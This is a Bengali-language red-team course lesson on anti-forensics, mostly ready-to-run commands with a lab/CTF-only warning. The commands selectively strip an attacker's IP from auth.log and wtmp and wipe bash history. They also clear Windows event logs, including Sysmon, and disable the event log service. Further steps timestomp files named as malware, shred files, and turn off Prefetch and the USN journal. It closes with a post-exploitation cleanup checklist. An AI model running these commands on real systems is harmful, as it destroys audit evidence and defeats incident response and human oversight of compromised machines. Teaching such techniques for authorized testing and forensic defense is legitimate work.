# ক্লাস ২১: Anti-Forensics — Log Wiping, Timestomping, Filesystem Artifacts, Memory Evasion 🧹

> **লেভেল:** Advanced | **সময়:** ৭ ঘণ্টা | **পূর্বশর্ত:** Linux/Windows administration, incident response basics

> ⚠️ **শুধুমাত্র lab/CTF/authorized red team engagements-এ।**

---

## 🎯 এই ক্লাসে যা শিখব

- Digital forensics কী evidence খোঁজে
- Linux log wiping techniques
- Windows event log clearing
- Timestomping — file timestamp manipulation
- Filesystem artifact hiding
- Memory artifact evasion
- Secure deletion
- Anti-forensic tool overview

---

## 🔬 What Forensics Looks For

```
DIGITAL FORENSICS EVIDENCE SOURCES:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

LINUX:
├── /var/log/auth.log    → SSH logins, sudo, su
├── /var/log/syslog      → System events
├── /var/log/apache2/    → Web server access
├── /var/log/nginx/      → Web server logs
├── /root/.bash_history  → Command history
├── /home/*/.bash_history
├── ~/.ssh/known_hosts   → Target SSH connections
├── /proc/               → Running process info
├── Last login records: /var/log/lastlog, /var/log/wtmp
└── File timestamps: atime, mtime, ctime

WINDOWS:
├── Event Logs: EVTX files in C:\Windows\System32\winevt\Logs\
│   ├── Security.evtx  → Logins, privilege use (4624, 4648, 4688)
│   ├── System.evtx    → Service installs, reboots
│   └── Application.evtx
├── Registry: HKCU\Software\Microsoft\Windows\CurrentVersion\Run
├── Prefetch: C:\Windows\Prefetch\ (what was executed!)
├── Shimcache (AppCompatCache): all executed EXEs
├── AmCache: hash of executed programs
├── LNK files: C:\Users\*\AppData\Roaming\Microsoft\Windows\Recent\
├── Jump lists
└── $MFT (Master File Table) — deleted file records!
```

---

## 🐧 Linux Log Wiping

```bash
# ═══════════════════════════════════════════════
# LINUX LOG TECHNIQUES
# ═══════════════════════════════════════════════

# 1. Clear bash history (current session):
history -c           # Clear in-memory history
history -w           # Write to file (now empty)
cat /dev/null > ~/.bash_history
unset HISTFILE       # Don't save history for this session

# Disable history for entire session:
export HISTSIZE=0
export HISTFILESIZE=0
export HISTFILE=/dev/null  # All history goes to /dev/null

# 2. Clear system logs:
# WARNING: This leaves its own evidence (log file missing = suspicious!)
# Selective removal is better:

# Clear auth.log entries about your IP:
IP_TO_REMOVE="192.168.1.100"
grep -v "$IP_TO_REMOVE" /var/log/auth.log > /tmp/auth_clean.log
cat /tmp/auth_clean.log > /var/log/auth.log
rm /tmp/auth_clean.log

# Clear entries about your user:
grep -v "attacker" /var/log/auth.log | \
    grep -v "Failed password" | \
    grep -v "Accepted publickey" > /tmp/clean.log
cat /tmp/clean.log > /var/log/auth.log

# 3. Truncate logs (often less suspicious than complete wipe):
truncate -s 0 /var/log/auth.log
: > /var/log/syslog   # bash truncation trick

# 4. Clear bash history for specific commands:
# ~/.bash_history is a file — manually edit it:
nano ~/.bash_history
# Delete just the malicious commands, save

# 5. Clear lastlog / wtmp / btmp:
# lastlog = /var/log/lastlog (binary file!)
# wtmp = /var/log/wtmp
# btmp = /var/log/btmp (failed logins)

# Overwrite with nulls for your entry:
# Use utmpdump to view/modify:
utmpdump /var/log/wtmp | grep -v "YOUR_IP" | \
    utmpdump -r > /tmp/wtmp.clean
cp /tmp/wtmp.clean /var/log/wtmp

# Or: zero out entire file:
cat /dev/null > /var/log/btmp

# 6. Clear SSH known_hosts:
# Your connections TO other servers are logged here:
sed -i '/target-server/d' ~/.ssh/known_hosts

# 7. Cover tracks at end of session:
# One-liner cleanup:
cat /dev/null > ~/.bash_history && \
for log in /var/log/auth.log /var/log/syslog /var/log/messages; do
    [ -f "$log" ] && : > "$log"
done && \
unset HISTFILE && \
history -c
```

---

## 🪟 Windows Event Log Manipulation

```powershell
# ═══════════════════════════════════════════════
# WINDOWS EVENT LOG CLEARING
# ═══════════════════════════════════════════════

# 1. Clear all event logs (noisy — creates EventID 1102):
wevtutil el | ForEach-Object { wevtutil cl "$_" }

# 2. Clear specific logs:
wevtutil cl Security       # Security log (logins, etc.)
wevtutil cl System
wevtutil cl Application
wevtutil cl "Microsoft-Windows-Sysmon/Operational"  # Sysmon!
wevtutil cl "Windows PowerShell"
wevtutil cl "Microsoft-Windows-PowerShell/Operational"

# 3. With cmd:
for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"

# 4. Disable Sysmon (before operations):
# sc stop sysmon
# sc delete sysmon
# (requires admin)

# 5. PowerShell: delete specific EventIDs:
# WARNING: EVTX manipulation tools needed for surgical removal
# Tools:
# → EvtxECmd (parsing only)
# → danderspritz EventLogEdit (NSA tool)
# → wiper (clears individual records without clearing entire log)

# 6. Via Metasploit (when you have a session):
# meterpreter> clearev    # Clears Application, System, Security logs

# 7. Disable Windows logging temporarily:
# (Very suspicious — triggers alerts on monitored systems)
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\EventLog\Security" `
    -Name "Start" -Value 4  # Disable service
# Re-enable after:
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\EventLog\Security" `
    -Name "Start" -Value 2  # Automatic
```

---

## ⏰ Timestomping

```bash
# ═══════════════════════════════════════════════
# TIMESTOMPING — Modify file timestamps
# Linux timestamps: atime (access), mtime (modify), ctime (change)
# ═══════════════════════════════════════════════

# 1. Linux timestamp manipulation:
# Set to a specific date (blends in with old files):
touch -t 202001011200 malware.sh        # Jan 1, 2020 12:00
touch -m -t 202001011200 malware.sh     # mtime only
touch -a -t 202001011200 malware.sh     # atime only

# Copy timestamps FROM a legitimate file:
touch -r /bin/ls malware.sh            # Same timestamp as /bin/ls
touch -r /etc/hostname malware.sh      # Same as hostname file

# 2. Full timestomp (all timestamps):
# debugfs can modify inode ctime on ext4:
sudo debugfs -w /dev/sda1 << 'EOF'
set_inode_field <inode_number> ctime 20200101120000
EOF

# 3. Python timestamp stomping:
python3 << 'EOF'
import os, time
target = "/tmp/malware.sh"
old_ts = os.path.getmtime("/bin/ls")         # Steal from legitimate file
os.utime(target, (old_ts, old_ts))           # Set atime + mtime
print(f"Timestamps set to: {time.ctime(old_ts)}")
EOF

# 4. Windows timestomping:
# PowerShell:
$f = Get-Item "C:\Temp\malware.exe"
$f.CreationTime   = [datetime]"2020-01-01 12:00:00"
$f.LastWriteTime  = [datetime]"2020-01-01 12:00:00"
$f.LastAccessTime = [datetime]"2020-01-01 12:00:00"

# Or batch change:
# Get-ChildItem | ForEach-Object { $_.LastWriteTime = "2020-01-01" }
```

---

## 🗑️ Secure File Deletion

```bash
# ═══════════════════════════════════════════════
# SECURE DELETION — overwrite before deleting
# Regular delete: file contents still on disk!
# ═══════════════════════════════════════════════

# 1. shred (multiple overwrites):
shred -vzu -n 3 malware.sh     # 3 overwrites + delete
shred -vzu -n 7 secret.txt     # 7 overwrites (DoD standard)

# 2. srm (secure-delete):
sudo apt install secure-delete
srm -vz malware.sh            # Secure remove
sfill /tmp/                   # Fill free space with zeros (wipe deleted)
smem                          # Wipe freed memory

# 3. dd overwrite:
dd if=/dev/urandom of=malware.sh bs=1M count=1
# Then delete:
rm malware.sh

# 4. Wipe entire disk partition (when decommissioning):
sudo dd if=/dev/urandom of=/dev/sdb bs=1M status=progress
sudo shred -vz /dev/sdb

# 5. Memory from RAM (swap):
sudo swapoff -a && sudo swapon -a  # Clear swap
# Or encrypt swap:
cat /etc/crypttab  # Check if swap is encrypted

# 6. /tmp cleanup:
find /tmp -user root -newer /tmp -exec rm -rf {} \;
# Better: Use tmpfs (in-memory /tmp — disappears on reboot):
grep tmpfs /etc/fstab
# tmpfs /tmp tmpfs defaults,noatime,mode=1777 0 0
```

---

## 🧹 Anti-Forensics Toolbox

```bash
# ═══════════════════════════════════════════════
# POPULAR ANTI-FORENSICS TOOLS
# ═══════════════════════════════════════════════

# 1. Timestomp (Metasploit):
# meterpreter> timestomp malware.exe -c "01/01/2020 12:00:00"
# meterpreter> timestomp malware.exe -f C:\\Windows\\System32\\notepad.exe

# 2. CCleaner (Windows — covers browser, recent files, etc.):
# Windows temp, prefetch, registry, browser history

# 3. BleachBit (Linux/Windows — like CCleaner):
bleachbit --clean system.rotated_logs \
    bash.history \
    thumbnails.cache

# 4. DBAN (Darik's Boot and Nuke) — full disk wipe:
# Boot from USB → wipe entire hard drive
# Passes: DoD 5220.22-M (7 passes), Gutmann (35 passes)

# 5. Wipe tool:
sudo apt install wipe
wipe -rf /tmp/sensitive_dir/

# 6. Prefetch disabling (Windows - stops Prefetch evidence):
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" \
    /v EnablePrefetcher /t REG_DWORD /d 0 /f

# 7. USN Journal disabling (Windows NTFS change journal):
fsutil usn deletejournal /D C:  # Delete change journal
fsutil usn createjournal M=0 A=0 C:  # Recreate disabled

# ═══════════════════════════════════════════════
# OPSEC CHECKLIST FOR POST-EXPLOITATION
# ═══════════════════════════════════════════════
echo "
POST-EXPLOITATION CLEANUP CHECKLIST:
[ ] Disable history before starting: export HISTFILE=/dev/null
[ ] Remove uploaded tools/payloads
[ ] Clear system logs (selectively)
[ ] Restore file timestamps
[ ] Remove persistence mechanisms
[ ] Clear browser/application caches
[ ] Verify no listening ports left open
[ ] Remove created users/accounts
[ ] Restore changed configurations
[ ] Check for residual processes
[ ] Wipe memory-resident artifacts
"
```

---

## ✅ চেকলিস্ট

- [ ] `export HISTFILE=/dev/null` দিয়ে history-less session শুরু করেছি
- [ ] /var/log/auth.log থেকে নিজের IP selective remove করেছি
- [ ] `touch -r` দিয়ে timestamp stomp করেছি
- [ ] `shred` দিয়ে sensitive file securely delete করেছি
- [ ] Windows event log `wevtutil` দিয়ে clear করেছি (lab VM)
- [ ] wtmp/lastlog clear করেছি
- [ ] Prefetch artifact সম্পর্কে জেনেছি
- [ ] Post-exploitation cleanup checklist ব্যবহার করেছি
